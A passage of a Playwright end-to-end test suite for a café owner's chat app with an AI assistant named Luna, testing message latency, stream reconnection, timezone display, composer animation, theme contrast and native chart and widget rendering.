  return <AssistantRuntimeProvider runtime={runtime}><ThreadPrimitive.Root data-reference="thread">
    <ThreadPrimitive.Viewport turnAnchor="top" data-reference="viewport"><ThreadPrimitive.Messages>{()=> <Row/>}</ThreadPrimitive.Messages>
      <ThreadPrimitive.ViewportFooter><ComposerPrimitive.Root data-reference="composer"><ComposerPrimitive.Input aria-label="Message"/>
      <AuiIf condition={s=>!s.composer.canCancel}><ComposerPrimitive.Send>Send</ComposerPrimitive.Send></AuiIf>
      <AuiIf condition={s=>s.composer.canCancel}><ComposerPrimitive.Cancel>Stop</ComposerPrimitive.Cancel></AuiIf>
      </ComposerPrimitive.Root></ThreadPrimitive.ViewportFooter>
    </ThreadPrimitive.Viewport></ThreadPrimitive.Root></AssistantRuntimeProvider>;
}
createRoot(document.getElementById("root")).render(<App/>);`);
    const {build}=await import("vite");
    const output=await build({configFile:false,logLevel:"error",define:{"process.env.NODE_ENV":JSON.stringify("production")},build:{write:false,minify:false,lib:{entry,formats:["iife"],name:"NativeConversationReference"}}});
    const bundle=(Array.isArray(output)?output:[output]).flatMap(result=>result.output).find(item=>item.type==="chunk"&&item.isEntry);
    expect(bundle).toBeTruthy();
    page.on("pageerror",error=>console.log("NATIVE_REFERENCE_PAGE_ERROR "+error.message));
    // Loopback is a secure context for native browser crypto, unlike an arbitrary HTTP host.
    await page.route("http://localhost:41739/**",route=>route.request().url().endsWith("/control.js")
      ?route.fulfill({contentType:"application/javascript",body:bundle.code})
      :route.fulfill({contentType:"text/html",body:'<!doctype html><html><head><style>body{margin:0;font:16px sans-serif}[data-reference=viewport]{height:90vh;overflow:auto}[data-reference=composer]{position:sticky;bottom:0;background:white}</style></head><body><div id="root"></div><script src="/control.js"></script></body></html>'}));
    await page.goto("http://localhost:41739/");
    const input=page.getByRole("textbox",{name:"Message"});
    await expect(input).toBeVisible();
    await page.evaluate(()=>{window.referenceNodes=[...document.querySelectorAll("[data-reference]")];});
    await input.fill("Reference first input");
    await page.getByRole("button",{name:"Send",exact:true}).click();
    await expect(page.getByText("Reference first input",{exact:true})).toBeVisible();
    await expect(page.getByRole("button",{name:"Stop",exact:true})).toBeEnabled();
    const start=Date.now();
    await page.getByRole("button",{name:"Stop",exact:true}).click();
    await expect.poll(()=>page.evaluate(()=>window.nativeAborts||0)).toBe(1);
    await expect(page.getByRole("button",{name:"Send",exact:true})).toBeVisible();
    const cancelledMs=Date.now()-start;
    await input.fill("Reference continuation");
    await page.getByRole("button",{name:"Send",exact:true}).click();
    await expect(page.getByText("Reference reply",{exact:true})).toBeVisible();
    const result=await page.evaluate(()=>({sameNodes:window.referenceNodes.every((node,index)=>node===document.querySelectorAll("[data-reference]")[index]),runs:window.nativeRuns,aborts:window.nativeAborts}));
    console.log("NATIVE_CONTINUITY_REFERENCE "+JSON.stringify({browser:testInfo.project.name,cancelledMs,...result}));
    expect(result).toEqual({sameNodes:true,runs:2,aborts:1});
  } finally { fs.rmSync(directory,{recursive:true,force:true}); }
});

test("mobile composer remains responsive across first and follow-up sends", async ({page}, testInfo) => {
  await page.goto(url() + "/");
  await page.fill("#email", ownerEmail);
  await page.fill("#password", ownerPassword);
  await page.getByRole("button",{name:"Sign in"}).click();
  await expect(page.getByRole("textbox",{name:/Message Luna/})).toBeVisible({timeout:30000});
  const nativeInput=page.locator(".aui-composer-root textarea");
  await expect(nativeInput).toHaveCount(1);
  await expect(nativeInput).toHaveCSS("border-top-width","0px");
  await expect(nativeInput).toHaveCSS("border-left-width","0px");
  await expect(page.locator('[data-slot="aui_composer-shell"]')).toHaveCSS("border-top-width","1px");
  // Force a browser paint between the word that a new chat was accepted, which opens it,
  // and its saved snapshot. They often arrive in the same network chunk locally.
  await page.evaluate(() => {
    const original = window.fetch.bind(window);
    window.fetch = async (url, init) => {
      const response = await original(url, init);
      if (!response.headers.get("Content-Type")?.startsWith("text/event-stream") || window.splitOpening) return response;
      let buffered = "";
      const body = response.body.pipeThrough(new TextDecoderStream()).pipeThrough(new TransformStream({
        async transform(chunk, controller) {
          if (window.splitOpening) return controller.enqueue(chunk);
          buffered += chunk;
          while (buffered.includes("\n\n")) {
            const end = buffered.indexOf("\n\n") + 2;
            const event = buffered.slice(0, end);
            buffered = buffered.slice(end);
            controller.enqueue(event);
            if (event.includes('"aicafe.stream.subscribed"')) {
              window.splitOpening = true;
              await new Promise(resolve => setTimeout(resolve, 400));
              if (buffered) controller.enqueue(buffered);
              buffered = "";
              return;
            }
          }
        },
        flush(controller) { if (buffered) controller.enqueue(buffered); }
      })).pipeThrough(new TextEncoderStream());
      return new Response(body, response);
    };
  });
  const delayMs=2000;
  const measurements=[];
  const first="UI latency first "+Date.now(), second="UI latency follow-up "+Date.now();
  const firstReply="FirstLatencyReply", secondReply="FollowupLatencyReply";

  async function roundTrip(prompt,reply,routePattern,phase){
    let release;
    const gate=new Promise(resolve=>{release=resolve});
    let count=0,arrival=0;
    const handler=async route=>{
      if(route.request().method()==="POST"){ count++; arrival=Date.now(); await gate; }
      await route.continue();
    };
    await page.route(routePattern,handler);
    await page.locator(".aui-composer-root textarea").fill(prompt);
    await page.evaluate(({prompt,reply})=>{
      // Record only synthetic fixture text, never production messages.
      const m={started:0,bubble:null,thread:null,indicator:null,nativeWorking:null,reply:null,release:null,genericSending:false,skeletonSeen:false,rootReplaced:false,viewportReplaced:false,composerReplaced:false,userReplaced:false,scrollMin:null,scrollMax:null};
      let root,viewport,composer,user;
      window.__ownerLatency=m;
      const visible=el=>!!el&&el.getClientRects().length>0&&getComputedStyle(el).visibility!=="hidden";
      function sample(){
        const elapsed=performance.now()-m.started;
        const copies=[...document.querySelectorAll("[data-slot=aui_user-message-root]")].filter(el=>visible(el)&&el.textContent.includes(prompt));
        m.maxCopies=Math.max(m.maxCopies??0,copies.length);
        const currentUser=copies[0];
        if(m.bubble===null&&currentUser){m.bubble=elapsed;user=currentUser;}
        if(user&&currentUser!==user)m.userReplaced=true;
        const currentRoot=document.querySelector(".thread-root"),currentViewport=document.querySelector("[data-slot=aui_thread-viewport]"),currentComposer=document.querySelector(".aui-composer-root textarea");
        if(root&&root!==currentRoot)m.rootReplaced=true;
        if(viewport&&viewport!==currentViewport)m.viewportReplaced=true;
        if(composer&&composer!==currentComposer)m.composerReplaced=true;
        if(currentViewport){const y=currentViewport.scrollTop;m.scrollMin=m.scrollMin===null?y:Math.min(m.scrollMin,y);m.scrollMax=m.scrollMax===null?y:Math.max(m.scrollMax,y);}
        if(["Sending…","Waiting for your input","Working…","Awaiting confirmation"].includes(document.querySelector('.working-pill[role="status"]')?.textContent))m.genericSending=true;
        if([...document.querySelectorAll('[role="status"]')].some(el=>visible(el)&&el.textContent.includes("Opening conversation")) || (user&&visible(document.querySelector('[data-slot="aui_thread-history-skeleton"]'))))m.skeletonSeen=true;
        if(m.thread===null&&visible(document.querySelector(".thread-root"))) m.thread=elapsed;
        const native=document.querySelector('[data-slot="aui_assistant-message-indicator"]');
        const nativeCancel=document.querySelector('.aui-composer-root button[aria-label="Cancel sending"],.aui-composer-root button[aria-label="Stop"]');
        // A custom pill cannot satisfy native submission/run evidence.
        if(m.indicator===null&&(visible(nativeCancel)||visible(native))) m.indicator=elapsed;
        if(m.nativeWorking===null&&visible(native)) m.nativeWorking=elapsed;
        if(m.reply===null&&[...document.querySelectorAll("[data-slot=aui_assistant-message-root]")].some(el=>visible(el)&&el.textContent.includes(reply))) m.reply=elapsed;
        if(elapsed<30000&&m.reply===null&&window.__ownerLatency===m) requestAnimationFrame(sample);
      }
      document.addEventListener("click",function mark(event){
        if(!event.target.closest('button[aria-label="Send"]')) return;
        document.removeEventListener("click",mark,true);
        m.started=performance.now();
        root=document.querySelector(".thread-root");viewport=document.querySelector("[data-slot=aui_thread-viewport]");composer=document.querySelector(".aui-composer-root textarea");
        requestAnimationFrame(sample);
      },true);
    },{prompt,reply});
    try{
      await page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true}).click();
      await expect.poll(()=>count).toBe(1);
      await expect(page.locator("[data-slot=aui_user-message-root]",{hasText:prompt})).toBeVisible({timeout:5000});
      await expect(page.locator("[data-slot=aui_user-message-root]",{hasText:prompt})).toHaveCount(1);
      await expect(page.locator(".thread-root")).toBeVisible();
      await expect(page.getByText("Awaiting confirmation",{exact:true})).toHaveCount(0);
      await expect(page.getByText("Working…",{exact:true})).toHaveCount(0);
      // Native pending progress must be visible before receipt; a pending
      // transport cannot safely expose provider session-wide cancellation.
      await expect.poll(()=>page.evaluate(()=>window.__ownerLatency.indicator)).not.toBeNull();
      // Hold a full, known network delay after the POST arrived.
      await new Promise(resolve=>setTimeout(resolve,Math.max(0,delayMs-(Date.now()-arrival))));
      await expect(page.locator("[data-slot=aui_assistant-message-root]",{hasText:reply})).toHaveCount(0);
    } finally {
      const observed=await page.evaluate(()=>{const m=window.__ownerLatency; if(m) m.release=performance.now()-m.started; return m;});
      console.log("OWNER_UI_PRE_RELEASE "+JSON.stringify({phase,browser:testInfo.project.name,postCount:count,...observed}));
      release();
    }
    await expect(page.locator("[data-slot=aui_assistant-message-root]",{hasText:reply})).toBeVisible({timeout:30000});
    await expect(page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true})).toBeVisible({timeout:30000});
    await expect.poll(()=>page.evaluate(()=>window.__ownerLatency.reply)).not.toBeNull();
    const measured=await page.evaluate(()=>window.__ownerLatency);
    const result={phase,browser:testInfo.project.name,forcedHoldMs:delayMs,sendToBubbleMs:Math.round(measured.bubble),sendToThreadMs:Math.round(measured.thread),sendToIndicatorMs:Math.round(measured.indicator),sendToNativeWorkingMs:measured.nativeWorking===null?null:Math.round(measured.nativeWorking),sendToReleaseMs:Math.round(measured.release),sendToReplyPrefixMs:Math.round(measured.reply),releaseToReplyPrefixMs:Math.round(measured.reply-measured.release),postCount:count};
    console.log("OWNER_UI_LATENCY "+JSON.stringify(result));
    Object.assign(result,{genericSending:measured.genericSending,skeletonSeen:measured.skeletonSeen,rootReplaced:measured.rootReplaced,viewportReplaced:measured.viewportReplaced,composerReplaced:measured.composerReplaced,userReplaced:measured.userReplaced,scrollMin:measured.scrollMin,scrollMax:measured.scrollMax});
    console.log("AICAFE_CONTINUITY "+JSON.stringify(result));
    measurements.push(result);
    expect(measured.maxCopies,phase+" visible copies of the sent message").toBe(1);
    expect(measured.started).toBeGreaterThan(0);
    expect(measured.bubble).not.toBeNull();
    expect(measured.bubble).toBeLessThan(measured.release);
    expect(measured.thread).not.toBeNull();
    expect(measured.thread).toBeLessThan(measured.release);
    expect(measured.indicator).toBeLessThan(measured.release);
    expect(measured.reply).toBeGreaterThanOrEqual(measured.release);
    expect(count).toBe(1);
    await expect(page.locator("[data-slot=aui_user-message-root]",{hasText:prompt})).toHaveCount(1);
    await page.unroute(routePattern,handler);
  }

  await roundTrip(first,firstReply,"**/api/workforce/*/conversations","new-thread");
  expect(await page.evaluate(() => window.splitOpening), "First send opened its chat before the saved history arrived").toBe(true);
  await roundTrip(second,secondReply,"**/api/managed-conversations/*","existing-thread");
  await page.reload();
  for(const prompt of [first,second]) await expect(page.locator("[data-slot=aui_user-message-root]",{hasText:prompt})).toHaveCount(1,{timeout:30000});
  for(const reply of [firstReply,secondReply]) await expect(page.locator("[data-slot=aui_assistant-message-root]",{hasText:reply})).toHaveCount(1,{timeout:30000});
  if(!desktop(testInfo)){
    const aligned=()=>page.evaluate(()=>{
      const box=document.querySelector(".aui-thread-viewport-footer")?.getBoundingClientRect();
      const viewport=window.visualViewport;
      return !!box&&!!viewport&&Math.abs(box.bottom-(viewport.offsetTop+viewport.height))<5;
    });
    await expect.poll(aligned).toBe(true);
    await page.setViewportSize({width:390,height:590});
    await expect.poll(aligned).toBe(true);
  }
  await expect(page.locator(".aui-user-message-content").last()).toHaveCSS("background-image",/linear-gradient/);
  await noHorizontalScroll(page);
  await testInfo.attach("owner-ui-latency",{body:JSON.stringify(measurements,null,2),contentType:"application/json"});
  await capture(page,"conversation-latency",testInfo);
  // Evaluate only after both rounds and evidence capture; a failure does not hide the other phase.
  for(const result of measurements){
    expect.soft(result.genericSending, result.phase+" duplicate Sending indicator").toBe(false);
    expect.soft(result.rootReplaced||result.viewportReplaced||result.composerReplaced||result.userReplaced, result.phase+" DOM continuity").toBe(false);
    expect.soft(result.skeletonSeen,result.phase+" opening skeleton after send").toBe(false);
  }
});

// Verify the shipped motion-path candidate, not six injected alternatives.
test("shipped composer glow rotates only while running and honors reduced motion",async({page},testInfo)=>{
  await signIn(page);
  const composer=page.locator(".aui-composer-root textarea");
  await composer.fill("Hello");
  await composer.press("Enter");
  await expect(page.getByText("I'll post what I find here, even if you close the app.",{exact:true})).toBeVisible({timeout:30000});
  await expect(page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true})).toBeVisible();
  const shell=page.locator('[data-slot="aui_composer-shell"]');
  for(const mode of ["motionpath","reduced"]){
    await page.emulateMedia({reducedMotion:mode==="reduced"?"reduce":"no-preference"});
    await composer.fill("Fixture glow benchmark "+mode);
    await composer.press("Enter");
    await expect(shell).toHaveAttribute("data-running","true");
    const supports=await shell.evaluate(()=>CSS.supports("offset-path","inset(0 round 22px)"));
    const animation=()=>shell.evaluate(el=>getComputedStyle(el,"::before").animationName);
    await expect.poll(animation).toBe(mode==="motionpath"&&supports?"glow-travel":"none");
    if (mode==="motionpath" && supports && await page.evaluate(()=>matchMedia("(max-width: 860px)").matches)) {
      const paint = await shell.evaluate(el=>{const s=getComputedStyle(el,"::before");return {width:parseFloat(s.width),shadow:s.boxShadow,filter:s.filter};});
      expect(paint.width).toBeLessThan(46);
      expect(paint.shadow).toBe("none");
      expect(paint.filter).toContain("drop-shadow");
    }
    const stop=page.getByRole("button",{name:"Stop",exact:true});
    const steer=page.getByRole("button",{name:"Send direction",exact:true});
    await expect(stop).toBeVisible();
    await expect(steer).toBeVisible();
    await expect(steer).toBeDisabled();
    const [stopBox,steerBox]=await Promise.all([stop.boundingBox(),steer.boundingBox()]);
    expect(stopBox.width).toBeGreaterThanOrEqual(40);
    expect(steerBox.width).toBe(stopBox.width);
    expect(steerBox.height).toBe(stopBox.height);
    await stop.click({trial:true});
    const before=await shell.boundingBox();
    await page.screenshot({path:path.join(shots,`${testInfo.project.name}-shipped-glow-${mode}-running-1.png`)});
    if(mode==="motionpath"&&supports){
      const offset=()=>shell.evaluate(el=>parseFloat(getComputedStyle(el,"::before").offsetDistance));
      const initial=await offset();
      expect(Number.isFinite(initial)).toBe(true);
      await expect.poll(async()=>{const change=Math.abs((await offset())-initial);return Math.min(change,100-change);},{timeout:2500}).toBeGreaterThan(12);
      await expect(shell).toHaveAttribute("data-running","true");
      await page.screenshot({path:path.join(shots,`${testInfo.project.name}-shipped-glow-${mode}-running-2.png`)});
    }
    const after=await shell.boundingBox();
    for(const key of ["x","y","width","height"]) expect(Math.abs(after[key]-before[key])).toBeLessThan(1);
    await expect(page.getByText("Glow benchmark complete "+mode,{exact:false}).last()).toBeVisible({timeout:30000});
    await expect(shell).not.toHaveAttribute("data-running","true");
    await expect.poll(animation).toBe("none");
    const send=page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true});
    await expect(send).toBeVisible();
    const sendBox=await send.boundingBox();
    expect(sendBox.width).toBe(stopBox.width);
    expect(sendBox.height).toBe(stopBox.height);
    await noHorizontalScroll(page);
    console.log("OWNER_SHIPPED_GLOW "+JSON.stringify({project:testInfo.project.name,mode,supports}));
  }
  const theme=await page.evaluate(()=>{const s=getComputedStyle(document.documentElement);return {primary:s.getPropertyValue("--primary").trim(),brand:s.getPropertyValue("--accent").trim(),background:s.getPropertyValue("--background").trim(),surface:s.getPropertyValue("--surface").trim()};});
  expect(theme.primary).toBe(theme.brand);
  expect(theme.background).toBe(theme.surface);
  // Exercise both explicit and system dark themes using the actual existing
  // Coffee bean/dark custom accent. No alternative stylesheet is injected.
  const contrast=async()=>page.locator(".aui-thread-root").evaluate(root=>{
    const probe=document.createElement("span");
    probe.style.backgroundColor="var(--primary)";
    probe.style.color="var(--primary-foreground)";
    root.append(probe);
    const style=getComputedStyle(probe);
    const canvas=document.createElement("canvas");canvas.width=canvas.height=1;
    const ctx=canvas.getContext("2d");
    const luminance=color=>{
      ctx.clearRect(0,0,1,1);ctx.fillStyle=color;ctx.fillRect(0,0,1,1);
      const values=[...ctx.getImageData(0,0,1,1).data].slice(0,3).map(v=>v/255).map(v=>v<=0.04045?v/12.92:((v+0.055)/1.055)**2.4);
      return 0.2126*values[0]+0.7152*values[1]+0.0722*values[2];
    };
    const a=luminance(style.backgroundColor),b=luminance(style.color);probe.remove();
    return (Math.max(a,b)+0.05)/(Math.min(a,b)+0.05);
  });
  const prior=await page.locator(".aui-thread-root").evaluate(el=>{const value=el.style.getPropertyValue("--emp");el.style.setProperty("--emp","#1A1A1A");return value;});
  try {
    await page.emulateMedia({colorScheme:"dark"});
    await expect.poll(contrast).toBeGreaterThanOrEqual(4.5);
    await page.evaluate(()=>document.documentElement.setAttribute("data-theme","dark"));
    await page.emulateMedia({colorScheme:"light"});
    await expect.poll(contrast).toBeGreaterThanOrEqual(4.5);
  } finally {
    await page.evaluate(()=>document.documentElement.removeAttribute("data-theme"));
    await page.locator(".aui-thread-root").evaluate((el,value)=>{if(value)el.style.setProperty("--emp",value);else el.style.removeProperty("--emp");},prior);
    await page.emulateMedia({colorScheme:"light"});
  }
  await capture(page,"shipped-glow-and-theme",testInfo);
});

test("on a device in another part of the world, shows its own time beside chats and the café's time for the café", async ({ browser }, testInfo) => {
  // The café is in California. Tokyo is on the next day for most of it, and its clock never shows the same time.
  const open = async timezoneId => {
    const context = await browser.newContext({ ...testInfo.project.use, timezoneId }), page = await context.newPage();
    await signIn(page);
    // The greeting is for the person holding the device.
    const hour = await page.evaluate(() => new Date().getHours());
    await expect(page.locator(".greet")).toContainText(hour < 5 ? /evening/i : hour < 12 ? /morning/i : hour < 18 ? /afternoon/i : /evening/i);
    await page.goto(url() + "/#work");
    await expect(page.locator(".lrow small", { hasText: "Every day at 6:40 AM" }).first()).toBeVisible({ timeout: 20_000 });
    return { context, page, read: async () => ({ routines: await page.locator("section[aria-label='Regular work'] .lrow small").allTextContents(),
      chats: await page.locator("section:is([aria-label='Working now'],[aria-label='Finished']) .side").allTextContents() }) };
  };
  const devices = await Promise.all([open("America/Los_Angeles"), open("Asia/Tokyo")]);
  try {
    await expect.poll(async () => {
      const [home, away] = await Promise.all(devices.map(device => device.read()));
      // A routine keeps the café's time and, away from it, says which zone that is. A chat's time is the device's own.
      const named = home.routines.map(words => words.replace(/(\d+:\d\d [AP]M)/, "$1 ZONE"));
      const kept = away.routines.map(words => words.replace(/ P[SD]T/, " ZONE"));
      const times = home.chats.flatMap((words, i) => /\d:\d\d/.test(words) ? [[words, away.chats[i]]] : []);
      return times.length && times.every(([here, there]) => here !== there) && JSON.stringify(named) === JSON.stringify(kept) ? "right" : JSON.stringify({ home, away });
    }, { timeout: 20_000 }).toBe("right");
    await capture(devices[0].page, "work-at-the-cafe", testInfo);
    await capture(devices[1].page, "work-from-tokyo", testInfo);
  } finally { await Promise.all(devices.map(device => device.context.close())); }
});

// The real reconnect route covers focus, draft, stable DOM identity, longer
// and shorter authoritative completions, missing items and a fresh reader.
// Do not duplicate this by substituting synthetic SSE at the browser.
for (const mode of ["native-completion", "saved-only", "missing-item"]) {
test("mobile composer remains stable: streamed text stays visible through the real native reconnect route and accepts a shorter completion (" + mode + ")", async ({ page, browser, request }, testInfo) => {
  await page.goto(url() + "/");
  await page.fill("#email", ownerEmail);
  await page.fill("#password", ownerPassword);
  await page.getByRole("button", { name: "Sign in" }).click();
  if (!desktop(testInfo)) await page.getByRole("button", { name: /Open menu/ }).click();
  await page.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
  await expectSavedThread(page);
  const composer = page.getByRole("textbox", { name: "Message Luna" });
  const label = mode + "-" + testInfo.project.name + "-" + Date.now();
  const input = "UI native reconnect proof " + label;
  const prefix = "Reconnect " + label + ": I checked";
  const corrected = prefix + " the stock";
  const shown = corrected + " ledger.";
  const finalText = mode === "missing-item" ? shown + " Delivery is due tomorrow." : mode === "saved-only" ? prefix : corrected;
  const marker = "Supplier confirmation is pending (" + label + ").";
  const readProof = async () => {
    const response = await request.get(process.env.OWNER_APP_AGENTS + "/fixture/reconnect-proof?label=" + encodeURIComponent(label));
    expect(response.ok()).toBe(true);
    return response.json();
  };
  const streamPath = /\/api\/managed-conversations\/[^/]+\/events$/;
  let connections = 0;
  page.on("request", request => {
    if (request.method() === "GET" && streamPath.test(new URL(request.url()).pathname)) connections++;
  });
  await composer.fill(input);
  await composer.press("Enter");
  const reply = page.getByText(shown, { exact: true });
  await expect(reply).toBeVisible({ timeout: 15000 });
  // The café's time went with the message to the employee. The owner never sees it.
  expect(await page.locator("body").textContent()).not.toContain("cafe_time");
  const first = await reply.elementHandle();
  await composer.fill("Please also check the invoice");
  await expect(composer).toBeFocused();
  await expect(page.getByText(marker, { exact: true })).toBeVisible({ timeout: 15000 });
  expect(connections).toBeGreaterThanOrEqual(1);
  const proof = await readProof();
  expect(proof.initialSubscriptions).toBeGreaterThanOrEqual(1);
  expect(proof.disconnected).toBe(true);
  expect(proof.renewedSubscriptions).toBeGreaterThanOrEqual(1);
  expect(proof.snapshotReads).toBeGreaterThanOrEqual(1);
  if (mode === "missing-item") {
    expect(proof.missingSnapshotReads).toBeGreaterThanOrEqual(1);
    expect(proof.progressReads).toBe(0);
  } else expect(proof.progressReads).toBeGreaterThanOrEqual(1);
  expect(proof.inputs).toBe(1);
  await expect(reply).toBeVisible();
  expect(await reply.evaluate((node, original) => node === original, first)).toBe(true);
  await expect(composer).toBeFocused();
  await expect(composer).toHaveValue("Please also check the invoice");
  await expect(page.getByText(finalText, { exact: true })).toBeVisible({ timeout: 15000 });
  await expect(reply).toHaveCount(0);
  if (mode === "saved-only") {
    // The shorter observed value must appear while the turn is still active,
    // not merely after terminal replacement.
    expect(await readProof()).toMatchObject({ correctionEmitted: true, completed: false, terminalTextEvents: 0, inputs: 1 });
    await expect(page.getByRole("button", { name: "Stop", exact: true })).toBeVisible();
  }
  await expect(page.getByRole("button", { name: "Stop", exact: true })).toHaveCount(0, { timeout: 15000 });
  await expect(page.getByText(finalText, { exact: true })).toHaveCount(1);
  await expect(composer).toHaveValue("Please also check the invoice");
  await noHorizontalScroll(page);
  await expect(page.locator("[data-slot=aui_user-message-root]",{hasText:input})).toHaveCount(1);
  // WebKit rounds the intersection rectangle at device-pixel boundaries (observed 99.36–99.40% with the entire bubble visible).
  // Allow only 2% geometry tolerance; this still rejects the originally reported sliver.
  await expect(page.locator("[data-slot=aui_user-message-root]",{hasText:input}).locator(".aui-user-message-content")).toBeInViewport({ratio:0.98});
  await capture(page, "native-stream-reconnect-" + mode, testInfo);
  await expect.poll(async () => (await readProof()).settledReads).toBeGreaterThanOrEqual(1);
  expect(await readProof()).toMatchObject({ completed: true, inputs: 1, terminalTextEvents: mode === "saved-only" ? 0 : 2 });
  const other = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  try {
    const second = await other.newPage();
    await signIn(second);
    await second.locator(".conv-item", { hasText: "Ready for Saturday's rush?" }).click();
    await expect(second.getByText(finalText, { exact: true })).toHaveCount(1, { timeout: 30000 });
    await expect(second.getByText(shown, { exact: true })).toHaveCount(0);
    await expect(second.getByText(input, { exact: true })).toHaveCount(1);
  } finally {
    await other.close();
  }
  expect((await readProof()).inputs).toBe(1);
});
}

test("maintained graphical registry renders diagram and owner-authorized map tiles",async({page},testInfo)=>{
  test.skip(!desktop(testInfo));
  await signIn(page);
  let tiles=0;
  await page.route("https://tile.openstreetmap.org/**",route=>{
    tiles++;
    return route.fulfill({contentType:"image/png",body:Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+/l9sAAAAASUVORK5CYII=","base64")});
  });
  const composer=page.locator(".aui-composer-root textarea");
  await composer.fill("Fixture graphical registry");
  await composer.press("Enter");
  await expect(page.getByText("Graphical registry ready.",{exact:true})).toBeVisible({timeout:30000});
  await expect(page.locator("[data-aui-mermaid-svg] svg")).toBeVisible();
  await expect(page.getByText("Fixture café",{exact:true})).toBeVisible();
  await expect(page.locator(".leaflet-container")).toHaveCount(0);
  expect(tiles).toBe(0);
  await page.getByRole("button",{name:"Load map from OpenStreetMap"}).click();
  await expect(page.locator(".leaflet-marker-icon")).toHaveCount(2);
  await expect.poll(()=>tiles).toBeGreaterThan(0);
  // The native viewport must not run underneath the owner shell header.
  // The prior overlay drew a white seam across a scrolled user bubble.
  const header=page.locator(".main > .topbar");
  const viewport=page.locator("[data-slot=aui_thread-viewport]");
  await expect(header).toBeVisible();
  await expect(viewport).toBeVisible();
  const headerBox=await header.boundingBox(), viewportBox=await viewport.boundingBox();
  expect(viewportBox.y).toBeGreaterThanOrEqual(headerBox.y+headerBox.height-1);
  expect(await viewport.evaluate(el=>getComputedStyle(el).paddingTop)).toBe("0px");
  await capture(page,"maintained-graphical-registry",testInfo);
});

test("native chart renders and exports without using the hosted computer",async({page},testInfo)=>{
  test.skip(!desktop(testInfo));
  await signIn(page);
  const requests=[];
  await page.route("https://example.invalid/native-image.png",route=>{requests.push(route.request().url());return route.fulfill({contentType:"image/png",body:Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+/l9sAAAAASUVORK5CYII=","base64")});});
  // Start the rich journey as a follow-up so the actual event stream, not
  // just the initial snapshot, verifies tools without an Activity bar.
  await page.locator(".aui-composer-root textarea").fill("Hello");
  await page.locator(".aui-composer-root textarea").press("Enter");
  await expect(page.getByText("I'll post what I find here, even if you close the app.",{exact:true})).toBeVisible({timeout:30000});
  await expect(page.locator(".aui-composer-root").getByRole("button",{name:"Send",exact:true})).toBeVisible();
  const prompt="Fixture native widget report";
  await page.locator(".aui-composer-root textarea").fill(prompt);
  await page.locator(".aui-composer-root textarea").press("Enter");
  const progress = page.locator("[data-slot=aui_assistant-message-root]", { hasText: "Fixture progress commentary" }).last();
  await expect(progress).toBeVisible({ timeout: 30000 });
  await expect(progress.locator('[data-slot="reasoning-trigger"]')).toHaveCount(0);
  await expect(progress.getByText("Fixture public reasoning summary", { exact: true })).toHaveCount(0);
  await expect(progress.getByRole("button",{name:/\d steps?/}).first()).toBeVisible({timeout:30000});
  await expect(page.getByRole("button",{name:"Stop",exact:true})).toBeVisible();
  await page.screenshot({path:path.join(shots,`${testInfo.project.name}-stream-tools.png`)});
  const chart=page.locator(".diagrammatic-chart svg");
  const spec=page.locator('[data-gf-spec="fixture_bound_result"]');
  await expect(spec).toContainText("Fixture source stock",{timeout:30000});
  await expect(chart).toBeVisible({timeout:30000});
  await expect(chart).toContainText("Coffee");
  const nativeChartPalette=await chart.evaluate(svg=>{
    const figure=svg.closest("[data-dg]")??svg;
    const style=getComputedStyle(figure);
    return {series:style.getPropertyValue("--dg-c1").trim(),token:style.getPropertyValue("--chart-1").trim()};
  });
  expect(nativeChartPalette.series).not.toBe("");
  expect(nativeChartPalette.series).toBe(nativeChartPalette.token);
  await expect(page.getByRole("button",{name:"SVG",exact:true})).toHaveCount(0);
  await expect(page.getByRole("button",{name:"Chart data",exact:true})).toHaveCount(0);
  const widget=page.locator('[data-gf-widget="fixture_local_state"]');
  await expect(widget).toBeVisible({timeout:30000});
  await expect(widget.locator("iframe")).toHaveAttribute("sandbox","allow-scripts");
  const frame=widget.frameLocator("iframe");
  await expect(frame.getByRole("button",{name:"Add locally"})).toBeVisible();
  const originalWidgetFrame=await (await widget.locator("iframe").elementHandle()).contentFrame();
  // Native frame receives the app's actual theme, and updates it in place.
  const frameRoot=frame.locator("html");
  const frameBackground=()=>frameRoot.evaluate(el=>getComputedStyle(el).getPropertyValue("--color-background").trim());
  const lightBackground=await frameBackground();
  expect(lightBackground).not.toBe("");
  const frameAccent=await frameRoot.evaluate(el=>getComputedStyle(el).getPropertyValue("--color-accent").trim());
  expect(frameAccent).not.toBe("");
  await page.emulateMedia({colorScheme:"dark"});
  await expect.poll(frameBackground).not.toBe(lightBackground);
  expect(await (await widget.locator("iframe").elementHandle()).contentFrame()).toBe(originalWidgetFrame);
  await page.emulateMedia({colorScheme:"light"});
  await expect.poll(frameBackground).toBe(lightBackground);
  await frame.getByRole("button",{name:"Add locally"}).click();
  await expect(frame.getByText("Total: 5",{exact:true})).toBeVisible();
  const reply=page.locator("[data-slot=aui_assistant-message-root]",{hasText:"Fixture chart and widget ready."});
  await expect(reply).toHaveCount(1,{timeout:30000});
  await expect(reply.getByText("Fixture progress commentary",{exact:true})).toBeHidden();
  await expect(reply.locator('[data-slot="reasoning-trigger"]')).toHaveCount(0);
  await expect(reply.locator('[data-slot="aui_message-text"]').filter({ hasText: "Fixture chart and widget ready." })).toBeVisible();
  await page.screenshot({path:path.join(shots,`${testInfo.project.name}-stream-final-answer.png`)});
  const task=reply.locator('[data-slot="task-card"]');
  await expect(task).toHaveCount(1);
  const tray=page.getByRole("button",{name:/1 task done/});
  await expect(tray).toBeVisible();
  await tray.click();
  await expect(page.getByRole("list",{name:"Tasks"}).locator("[data-slot=aui_task-tray-item]")).toHaveCount(1);
  await tray.click();
  const transcript = task.getByRole("button").first();
  await transcript.press("Enter");
  await expect(transcript).toHaveAttribute("aria-expanded","true");
  await expect(task.getByText("Fixture delegated stock analysis",{exact:true})).toBeVisible();
  const image=reply.getByRole("button",{name:/Load from example\.invalid/});
  await expect(image).toBeVisible();
  expect(requests).toHaveLength(0);
  await image.click();
  await expect.poll(()=>requests.length).toBe(1);
  await expect(reply.getByRole("img",{name:"Fixture external image"})).toBeVisible();
